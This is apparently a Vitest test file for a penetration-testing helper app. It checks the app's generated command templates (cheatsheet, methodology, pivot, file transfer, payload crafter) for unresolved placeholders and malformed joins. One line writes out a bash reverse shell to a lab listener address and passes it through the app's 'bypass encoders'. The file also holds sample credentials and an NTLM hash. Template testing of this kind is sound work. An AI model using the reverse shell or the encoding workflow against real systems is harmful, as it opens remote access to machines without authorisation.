/**
 * Command template audit (guard rail).
 *
 * Collects every copyable text template the app generates (cheatsheet, methodology checklist,
 * pivot graph, file transfer, payload crafter) with a FULL variable set and flags three kinds of
 * template mistakes:
 *   leftover - an unresolved `{UPPER_CASE}` token survived substitution
 *   joined   - two commands glued together with " or " outside quotes
 *   fallback - a default placeholder value (10.10.14.X, HASH, ...) survived although variables were given
 *
 * KNOWN_FAILURES lists the ids that fail today. It can only shrink: a new offender fails the test,
 * and so does a listed id that no longer fails (remove it from the list when you fix it).
 */
import { describe, it, expect } from 'vitest';
import { INITIAL_CHEATSHEET } from '../../data/cheatsheetsData';
import { MASTER_METHODOLOGY_FRAMEWORK } from '../../data/methodologyFramework';
import { interpolateCommand } from '../../utils/helpers';
import { generatePivotCommands } from '../../utils/pivotCommandUtils';
import { generateFileTransferMethods, generateTtyStabilizationSteps } from '../../utils/offensiveTransferUtils';
import {
  ENCODER_OPTIONS,
  applyBypassEncoder,
  getTacticalPayloads,
} from '../../utils/payloadCrafterUtils';
import { ATTACK_EDGE_TYPES } from '../../types/graph';
import type { AttackGraphEdge, GlobalVariables } from '../../types';

type CheckName = 'leftover' | 'joined' | 'fallback';

export const KNOWN_FAILURES: Record<CheckName, string[]> = {
  leftover: [
    'methodology:p02-banner-grab#0',
    'methodology:p02-nse-scripts#0',
    'methodology:p02-web-vhosts#0',
    'methodology:p03-cve-search#0',
    'methodology:p08-dump-hashes#0',
  ],
  joined: [
    'methodology:p02-banner-grab#0',
    'methodology:p02-smb-shares#0',
    'methodology:p02-ssh-banner#0',
    'methodology:p02-rdp-winrm-status#0',
    'methodology:p02-db-default-accounts#0',
    'methodology:p02-redis-unauth#0',
    'methodology:p04-web-injection#0',
    'methodology:p04-db-oob-exec#0',
    'methodology:p04-cred-access-remote#0',
    'methodology:p05-network-routing#0',
    'methodology:p06-automated-script#0',
    'methodology:p06-internal-ports#0',
    'methodology:p06-scheduled-tasks#0',
    'methodology:p06-credential-scavenge#0',
    'methodology:p07-win-stored-creds#0',
    'methodology:p08-extract-flags#0',
    'methodology:p08-dump-hashes#0',
  ],
  fallback: [
    'pivot:ad-trust-parent-child:listenerCommand',
    'pivot:ad-trust-parent-child:quickCopyText',
  ],
};

// ---------------------------------------------------------------------------
// Full variable set
// ---------------------------------------------------------------------------
const LHOST = '10.10.14.5';
const LPORT = '4444';
const TARGET = '10.129.1.20';
const SOURCE = '10.129.1.30';
const DC_IP = '10.129.1.10';
const USER = 'alice';
const PASSWORD = 'Passw0rd!';
const DOMAIN = 'corp.local';
const HASH = 'aad3b435b51404eeaad3b435b51404ee:8846f7eaee8fb117ad06bdd830b7586c';

const VARS: GlobalVariables = {
  lhost: LHOST,
  lport: LPORT,
  targetIp: TARGET,
  interface: 'tun0',
  domain: DOMAIN,
  dcIp: DC_IP,
  user: USER,
  cred: PASSWORD,
  wordlist: '/usr/share/wordlists/rockyou.txt',
  customVars: {
    DOMAIN,
    USER,
    PASSWORD,
    HASH,
    DC_IP,
    CRED: PASSWORD,
    WORDLIST: '/usr/share/wordlists/rockyou.txt',
    // Values a user types in when a command needs them (the UI shows them as "Missing" until set).
    NTLM_HASH: '8846f7eaee8fb117ad06bdd830b7586c',
    CA_NAME: 'corp-DC01-CA',
    TEMPLATE: 'UserAuthentication',
  },
};

// ---------------------------------------------------------------------------
// Collection
// ---------------------------------------------------------------------------
interface Collected {
  id: string;
  module: string;
  text: string;
}

const collected: Collected[] = [];
const add = (module: string, id: string, text: string) => collected.push({ id, module, text });

for (const entry of INITIAL_CHEATSHEET) {
  add('cheatsheet', `cheatsheet:${entry.id}`, interpolateCommand(entry.commandTemplate, VARS));
}

for (const phase of MASTER_METHODOLOGY_FRAMEWORK) {
  for (const sub of phase.subcategories) {
    for (const item of sub.items) {
      if (!item.commandSnippet) continue;
      add('methodology', `methodology:${item.id}#0`, interpolateCommand(item.commandSnippet, VARS));
    }
  }
}

for (const type of ATTACK_EDGE_TYPES) {
  const edge: AttackGraphEdge = {
    id: `edge-${type}`,
    sourceId: 'src',
    targetId: 'tgt',
    type,
    status: 'potential',
    createdAt: '2026-01-01T00:00:00.000Z',
  };
  const set = generatePivotCommands(edge, SOURCE, TARGET, LHOST, LPORT, {
    user: USER,
    domain: DOMAIN,
    hash: HASH,
    password: PASSWORD,
  });
  for (const [field, text] of Object.entries(set)) add('pivot', `pivot:${type}:${field}`, text);
}

for (const m of generateFileTransferMethods({
  lhost: LHOST,
  lport: LPORT,
  filename: 'linpeas.sh',
  targetIp: TARGET,
  user: USER,
  cred: PASSWORD,
})) {
  add('transfer', `transfer:generateFileTransferMethods:${m.id}`, m.commandTemplate);
}
for (const step of generateTtyStabilizationSteps({ rows: 40, cols: 120 })) {
  if (step.isKeystroke) continue;
  add('transfer', `transfer:generateTtyStabilizationSteps:step${step.step}`, step.command);
}

for (const p of getTacticalPayloads({
  lhost: LHOST,
  lport: LPORT,
  targetIp: TARGET,
  domain: DOMAIN,
  user: USER,
  password: PASSWORD,
})) {
  add('crafter', `crafter:getTacticalPayloads:${p.id}`, p.commandTemplate);
}
for (const enc of ENCODER_OPTIONS) {
  add(
    'crafter',
    `crafter:applyBypassEncoder:${enc.id}`,
    applyBypassEncoder(`bash -i >& /dev/tcp/${LHOST}/${LPORT} 0>&1`, enc.id)
  );
}

// ---------------------------------------------------------------------------
// Checks
// ---------------------------------------------------------------------------
/** Same shape the UI treats as a variable token; `${VAR}` shell syntax and `THM{...}` flags are ignored. */
const LEFTOVER_RE = /(?<![$A-Za-z0-9])\{[A-Z][A-Z0-9_]*\}/;

/** Remove single/double quoted segments so prose inside quotes cannot trigger the " or " check. */
function stripQuoted(text: string): string {
  return text.replace(/"(?:[^"\\]|\\.)*"/g, '""').replace(/'[^']*'/g, "''");
}

const FALLBACK_RES: RegExp[] = [
  /10\.10\.14\.X/,
  /10\.10\.10\.[XY]/,
  /<IP>/,
  /(?<![{<\w])TARGET_IP(?![}>\w])/,
  /\bLHOST\b(?!=)/,
  /\bHASH\b/,
  /S-1-5-21-CHILD/,
];

const CHECKS: Record<CheckName, (text: string) => boolean> = {
  leftover: (text) => LEFTOVER_RE.test(text),
  joined: (text) => / or /.test(stripQuoted(text)),
  fallback: (text) => FALLBACK_RES.some((re) => re.test(text)),
};

function offendersFor(check: CheckName): string[] {
  return collected.filter((c) => CHECKS[check](c.text)).map((c) => c.id);
}

describe('command template audit', () => {
  it('collects uniquely-identified templates', () => {
    const ids = collected.map((c) => c.id);
    expect(new Set(ids).size, 'duplicate collected ids').toBe(ids.length);
    expect(collected.length).toBeGreaterThan(0);
  });

  it('prints a per-module coverage summary', () => {
    const counts: Record<string, number> = {};
    for (const c of collected) counts[c.module] = (counts[c.module] ?? 0) + 1;
    process.stdout.write(`[commandAudit] collected texts per module: ${JSON.stringify(counts)} (total ${collected.length})\n`);
    expect(Object.keys(counts).length).toBeGreaterThan(0);
  });

  const labels: Record<CheckName, string> = {
    leftover: 'LEFTOVER: no {UPPER_CASE} token remains after substitution',
    joined: 'JOINED: no " or " glues two commands together',
    fallback: 'FALLBACK: no default placeholder value remains when variables are given',
  };

  for (const check of ['leftover', 'joined', 'fallback'] as const) {
    it(labels[check], () => {
      const offenders = offendersFor(check);
      const known = new Set(KNOWN_FAILURES[check]);
      const fresh = offenders.filter((id) => !known.has(id));
      const stale = KNOWN_FAILURES[check].filter((id) => !offenders.includes(id));
      const messages = [
        ...fresh.map((id) => `NEW ${check} offender (fix the template): ${id}`),
        ...stale.map((id) => `remove from KNOWN_FAILURES.${check}: ${id}`),
      ];
      expect(messages, messages.join('\n')).toEqual([]);
    });
  }
});
